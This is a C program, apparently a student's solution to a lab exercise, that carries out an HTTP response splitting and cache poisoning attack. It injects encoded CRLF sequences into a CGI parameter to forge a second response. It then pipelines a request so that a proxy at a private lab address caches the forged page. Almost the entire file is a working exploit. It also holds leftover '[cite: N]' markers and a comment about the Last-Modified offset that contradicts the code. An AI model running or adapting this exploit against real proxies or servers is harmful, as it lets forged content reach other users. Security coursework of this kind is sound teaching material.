/*
 * ex4_splitting.c
 * HTTP Response Splitting Attack
 * * Compile with: 
 * gcc -Wall -Wextra -Werror -Wconversion ex4_splitting.c -o ex4_splitting
 */

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <arpa/inet.h>
#include <time.h>

// --- CONFIGURATION ---
// Student ID to inject (REPLACE THIS)
#define STUDENT_ID "208494443"

// Target Configuration [cite: 42, 43, 64]
#define PROXY_IP "192.168.1.202"
#define PROXY_PORT 8080
#define WEB_SERVER_IP "192.168.1.201" 

// Vulnerable Page Configuration [cite: 64, 104]
// IMPORTANT: You must check 'doomle.html' to find the actual parameter name.
// Update this value (e.g., "id", "course", "query").
#define VULN_PARAM "course_id" 

// Page to poison [cite: 12]
#define TARGET_PAGE "/67607.html"

// Buffer sizes
#define BUF_SIZE 4096
#define PAYLOAD_SIZE 2048

void error_exit(const char *msg) {
    perror(msg);
    exit(1);
}

// Function to get a formatted Last-Modified date
// Logic: Current Time - 1 Hour. 
// This ensures it is "older than the time of the attack" [cite: 101]
// and likely "newer than the genuine page"[cite: 102].
void get_last_modified(char *buffer, size_t size) {
    time_t now = time(NULL);
    // Subtract 10 minutes (600 seconds) to ensure positive cache age calculation
    // Formula: (Current - LastModified) * 0.1 
    time_t past = now - 600; 
    struct tm *tm_info = gmtime(&past);
    // Format: Mon, 01 Jan 2024 00:00:00 GMT
    strftime(buffer, size, "%a, %d %b %Y %H:%M:%S GMT", tm_info);
}

int main(void) {
    int sock;
    struct sockaddr_in server_addr;
    char buffer[BUF_SIZE];
    char injected_response[PAYLOAD_SIZE];
    char payload_encoded[PAYLOAD_SIZE * 3]; // Safety margin for encoding
    char last_modified[64];
    char content_len_str[32];
    
    // 1. Prepare the Body of the Poisoned Page
    // Format: <HTML>submitter's-id</HTML> [cite: 67]
    const char *poison_body_fmt = "<HTML>%s</HTML>";
    char poison_body[128];
    snprintf(poison_body, sizeof(poison_body), poison_body_fmt, STUDENT_ID);
    size_t body_len = strlen(poison_body);
    snprintf(content_len_str, sizeof(content_len_str), "%zu", body_len);

    // 2. Prepare the Injected Response Headers
    // Note: Do not add the Date header [cite: 71]
    // We use Last-Modified to force caching.
    get_last_modified(last_modified, sizeof(last_modified));

    // Construct the second response (the one the proxy will cache for the victim request)
    snprintf(injected_response, sizeof(injected_response),
             "HTTP/1.1 200 OK\r\n"
             "Content-Type: text/html\r\n"
             "Content-Length: %s\r\n"
             "Last-Modified: %s\r\n"
             "\r\n"
             "%s",
             content_len_str, last_modified, poison_body);

    // 3. URL Encode the Injected Response
    // We need to encode special chars like space, \r, \n for the URL parameter.
    // However, the "Splitter" magic happens with decoded \r\n. 
    // The browser/client sends encoded, server decodes, then reflects.
    // We manually encode specific chars to be safe.
    // %0d%0a is CRLF. %20 is space.
    
    memset(payload_encoded, 0, sizeof(payload_encoded));
    char *ptr = payload_encoded;
    
    // A. Terminate the FIRST response early [cite: 78, 86]
    // We inject CRLF + Content-Length: 0 + CRLF CRLF
    // This makes the proxy think the first response ends here.
    strcpy(ptr, "foobar%0d%0aContent-Length:%200%0d%0a%0d%0a");
    ptr += strlen(ptr);

    // B. Append the SECOND (Injected) Response
    for (size_t i = 0; i < strlen(injected_response); i++) {
        char c = injected_response[i];
        if (c == ' ') {
            strcpy(ptr, "%20");
            ptr += 3;
        } else if (c == '\r') {
            strcpy(ptr, "%0d");
            ptr += 3;
        } else if (c == '\n') {
            strcpy(ptr, "%0a");
            ptr += 3;
        } else if (c == ':') {
             // Encode colon just in case, though usually fine
             strcpy(ptr, "%3a");
             ptr += 3;
        } else if (c == '<') {
             strcpy(ptr, "%3c");
             ptr += 3;
        } else if (c == '>') {
             strcpy(ptr, "%3e");
             ptr += 3;
        } else {
            *ptr++ = c;
        }
    }
    *ptr = '\0';

    // 4. Connect to Proxy
    if ((sock = socket(AF_INET, SOCK_STREAM, 0)) < 0) {
        error_exit("Socket creation failed");
    }

    server_addr.sin_family = AF_INET;
    server_addr.sin_port = htons(PROXY_PORT);
    if (inet_pton(AF_INET, PROXY_IP, &server_addr.sin_addr) <= 0) {
        error_exit("Invalid address");
    }

    if (connect(sock, (struct sockaddr *)&server_addr, sizeof(server_addr)) < 0) {
        error_exit("Connection failed");
    }

    // 5. Send the Splitter Request + Innocent Request [cite: 78, 80]
    // Both must be sent on the same TCP connection[cite: 81].
    // Request 1: The attack (injects the second response into the stream)
    // Request 2: The innocent request (matches the injected response)
    
    memset(buffer, 0, sizeof(buffer));
    int len = snprintf(buffer, sizeof(buffer),
        // --- Request 1 ---
        "GET /cgi-bin/course_selector?%s=%s HTTP/1.1\r\n"
        "Host: %s\r\n"
        "Connection: Keep-Alive\r\n" 
        "\r\n"
        // --- Request 2 ---
        "GET %s HTTP/1.1\r\n"
        "Host: %s\r\n" // Host matches the attack attempt [cite: 51]
        "Connection: Close\r\n"
        "\r\n",
        VULN_PARAM, payload_encoded, PROXY_IP, // Req 1 params
        TARGET_PAGE, PROXY_IP                  // Req 2 params
    );

    if (len < 0 || len >= BUF_SIZE) {
        fprintf(stderr, "Buffer too small\n");
        exit(1);
    }

    // Send all data
    if (send(sock, buffer, (size_t)len, 0) != len) {
        error_exit("Send failed");
    }

    // We don't strictly need to read the response for the attack to work,
    // but we should close cleanly.
    close(sock);

    return 0; // Exit code 0 required [cite: 289]
}